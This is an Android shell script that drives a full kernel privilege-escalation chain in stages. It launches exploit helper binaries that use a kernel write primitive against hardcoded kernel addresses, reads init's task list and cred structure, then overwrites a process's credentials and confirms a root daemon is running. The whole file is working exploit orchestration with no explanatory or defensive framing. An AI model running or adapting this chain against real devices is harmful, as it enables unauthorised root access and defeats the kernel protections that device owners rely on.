#!/system/bin/sh
# y7s round driver: full chain in one shot, self-checking, state to /data/local/tmp/round-$TAG.state
# usage: setsid sh /data/local/tmp/round5.sh TAG
TAG=$1
D=/data/local/tmp
S=$D/round-$TAG.state
BASE=0xffffff8009eaa630
echo "STAGE=start $(date)" > $S

# PHASE1 via chain28 (internal shots, ~72s)
rm -f $D/c$TAG.out
setsid sh $D/chain28.sh p2abs$TAG > $D/c$TAG.out 2>&1 < /dev/null &
sleep 74
P1=$(tail -1 $D/c$TAG.out)
case "$P1" in
  *PHASE1-DONE*) ;;
  *) echo "STAGE=FAIL phase1: $P1" >> $S; exit 1 ;;
esac
KPID=$(echo "$P1" | sed 's/.*kpid=//;s/ .*//')
RC640=$(echo "$P1" | sed 's/.*rc640=//;s/ .*//')
echo "STAGE=phase1_ok kpid=$KPID" >> $S

# VERIFY tail
VW=$(grep -a VERIFY $D/c22_p2abs$TAG.keep.log | sed 's/.*--wptr //;s/ .*//')
case "$VW" in
  0x*) ;;
  *) echo "STAGE=FAIL verify_parse: [$VW]" >> $S; exit 1 ;;
esac
setsid nohup $D/g4y7s_w20 --keeper --wptr $VW $BASE --rawx --log $D/vt$TAG.log > /dev/null 2>&1 < /dev/null &
sleep 80
VP=$(grep -a gadget $D/vt$TAG.log | sed 's/.*payload=//;s/ .*//'); case "$VP" in *733779) ;; *) echo "STAGE=FAIL verify_payload [$VP]" >> $S; exit 1 ;; esac
echo "STAGE=verify_ok" >> $S

# F2a: read &pid1.tasks
setsid nohup $D/g4y7s_w20 --keeper --wptr 0xffffff8009dfc248 $BASE --log $D/f2a_$TAG.log > /dev/null 2>&1 < /dev/null &
sleep 82
F2=$(grep -a gadget $D/f2a_$TAG.log | sed 's/.*payload=//;s/ .*//')
case "$F2" in
  0xfffff*) ;;
  *) echo "STAGE=FAIL f2a: [$F2]" >> $S; exit 1 ;;
esac
L=$(grep -a gadget $D/f2a_$TAG.log | sed 's/.*collateral(side-write value)=//;s/ .*//')
echo "STAGE=f2a_ok L=$L" >> $S

# F4: read pid1_cred (X = pid1_task+0x640 = F2 - 0x508 + 0x640 = F2 + 0x138)
X=$($D/y7calc $F2 138)
case "$X" in
  0xfffff*) ;;
  *) echo "STAGE=FAIL calc: [$X]" >> $S; exit 1 ;;
esac
setsid nohup $D/g4y7s_w20 --keeper --wptr $X $BASE --rawx --log $D/f4_$TAG.log > /dev/null 2>&1 < /dev/null &
sleep 82
F4=$(grep -a gadget $D/f4_$TAG.log | sed 's/.*payload=//;s/ .*//')
case "$F4" in
  0xfffff*) ;;
  *) echo "STAGE=FAIL f4: [$F4]" >> $S; exit 1 ;;
esac
echo "STAGE=f4_ok cred=$F4" >> $S

# F5: crown
setsid nohup $D/g4y7s_w20 --keeper --wptr $F4 $RC640 --raw --log $D/f5_$TAG.log > /dev/null 2>&1 < /dev/null &
sleep 58
NM=$(head -2 /proc/$KPID/status | head -1)
case "$NM" in
  *i7rootd*) ;;
  *) echo "STAGE=FAIL crown: [$NM]" >> $S; exit 1 ;;
esac
echo "STAGE=READY slide_base=$L kpid=$KPID" >> $S
echo "STAGE=done $(date)" >> $S
